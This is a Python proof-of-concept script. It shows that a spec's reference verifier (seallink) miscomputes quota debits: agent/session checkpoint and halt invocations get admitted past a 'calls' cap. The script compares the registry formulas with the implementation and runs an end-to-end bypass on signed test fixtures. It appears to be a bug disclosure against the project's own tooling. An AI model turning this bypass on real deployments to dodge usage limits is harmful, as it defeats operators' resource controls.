#!/usr/bin/env python3
"""PoC — compute_quota_debit diverges from registry/constraints.json (quota bypass).

registry/constraints.json (normative SSOT) says:
  seallink/count  reserve = 0 if (action == 'agent/session' and unit == 'starts' and op in (checkpoint, halt)) else 1
  seallink/bytes  reserve = parse_uint64_str(size_bytes or max_output_bytes or max_bytes or '1')
tools/seallink_verifier.py:637 compute_quota_debit drops the `unit == 'starts'` guard and evaluates
max_output_bytes BEFORE size_bytes.  admit_and_reserve (:9153) and verify_bearer_session (:11076) call it for
EVERY quota on the matched capability, so an agent/session grant capped at N `calls` (or `requests`,
`operations`, ...) can be driven with unlimited `checkpoint` / `halt` invocations.

usage: python3 -I poc_quota_agent_session_unit_bypass.py <seallink-spec checkout>
"""
from __future__ import annotations

import copy
import json
import sys

ROOT = sys.argv[1]
sys.path.insert(0, ROOT + "/tools")
import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402
import build_refusal_matrix as rm  # noqa: E402

reg = json.load(open(ROOT + "/registry/constraints.json", encoding="utf-8"))
kinds = {k["kind"]: k for k in reg["standard_quota_kinds"]}


class _Args(dict):
    """registry formulas index arguments['x'] for optional args: treat missing keys as falsy."""

    def __getitem__(self, k):  # noqa: D401
        return self.get(k)


def registry_reserve(action: str, quota: dict, arguments: dict) -> int:
    """Literal evaluation of the registry reserve_formula strings (the normative oracle)."""
    env = {"action": action, "unit": quota["unit"], "arguments": _Args(arguments), "parse_uint64_str": int}
    return int(eval(kinds[quota["kind"]]["reserve_formula"], {"__builtins__": {}}, env))  # noqa: S307 (trusted repo file)


print("[A] registry formula vs reference compute_quota_debit")
print(f"    count formula: {kinds['seallink/count']['reserve_formula']}")
mismatch = 0
for unit in ("starts", "calls", "requests", "operations", "messages"):
    for op in ("start", "checkpoint", "halt"):
        q = {"kind": "seallink/count", "max": "1", "resource": "station:id/station-a:slot1", "unit": unit, "window": "term"}
        args = {"config_sha256": "00" * 32, "op": op, "session_slot": "slot1"}
        ref_r, _ = sv.compute_quota_debit("agent/session", args, q)
        reg_r = registry_reserve("agent/session", q, args)
        flag = "" if ref_r == reg_r else "   <-- MISMATCH"
        mismatch += ref_r != reg_r
        print(f"    agent/session op={op:<10} unit={unit:<10} registry={reg_r} reference={ref_r}{flag}")
qb = {"kind": "seallink/bytes", "max": "100", "resource": "r", "unit": "bytes", "window": "term"}
args_b = {"size_bytes": "1000000", "max_output_bytes": "1"}
print(f"    bytes formula: {kinds['seallink/bytes']['reserve_formula']}")
print(f"    seallink/bytes args={args_b}: registry={registry_reserve('x/y', qb, args_b)} reference={sv.compute_quota_debit('x/y', args_b, qb)[0]}"
      "   <-- MISMATCH (no registered action has both today; latent for profiles)")
print(f"    => {mismatch} count-unit mismatches")

print("\n[B] end-to-end: agent/session grant with an extra `calls` quota max=1 (term), 3 checkpoint invocations")
f = rm._contract_fx()
gp = copy.deepcopy(f["bundle"]["grants"][0]["payload"])
tgt = gp["capabilities"][0]["target"]
gp["capabilities"][0]["quotas"] = sorted(
    gp["capabilities"][0]["quotas"] + [{"kind": "seallink/count", "max": "1", "resource": tgt, "unit": "calls", "window": "term"}],
    key=lambda q: (q["kind"], q["resource"], q["unit"], q["window"]),
)
rm._reanchor_grant(f, gp)
j = sv.FencedJournal.from_dict(copy.deepcopy(f["journal"]))
v = sv.Tier1Verifier()
admits = 0
for i in range(3):
    p = copy.deepcopy(f["invocation"]["payload"])
    p["arguments"] = {"config_sha256": p["arguments"]["config_sha256"], "op": "checkpoint", "session_slot": "slot1"}
    p["nonce"] = sl.sha256(f"poc-quota-nonce-{i}".encode()).hex()
    inv = sl.sign_envelope(p, [f["_keys"]["agent_req"]["sk"]])
    r = v.verify_invocation(inv, copy.deepcopy(f["bundle"]), sv.ChainView(copy.deepcopy(f["chain"])), j, copy.deepcopy(f["executor_cfg"]),
                            actual_message_meta=f.get("actual_message_meta"))
    calls = [ln for ln in (r.details or {}).get("reserved_ops", []) if ln["quota"]["unit"] == "calls"]
    admits += r.verdict == "ADMIT"
    print(f"    checkpoint #{i + 1}: {r.verdict} {r.refusal_code} | reserved on `calls`: {[c['reserve'] for c in calls]}"
          f" | registry would reserve 1 (cumulative {i + 1} > max 1 => QUOTA_EXCEEDED from #2)" if i else
          f"    checkpoint #{i + 1}: {r.verdict} {r.refusal_code} | reserved on `calls`: {[c['reserve'] for c in calls]}")
used = {k: u for k, u in j.quotas_used.items() if "|calls|" in k[1]}
print(f"    journal quotas_used for `calls`: {used}")
print(f"\nRESULT: {'CONFIRMED' if mismatch and admits == 3 else 'NOT REPRODUCED'} — {admits}/3 checkpoints admitted against a calls cap of 1")
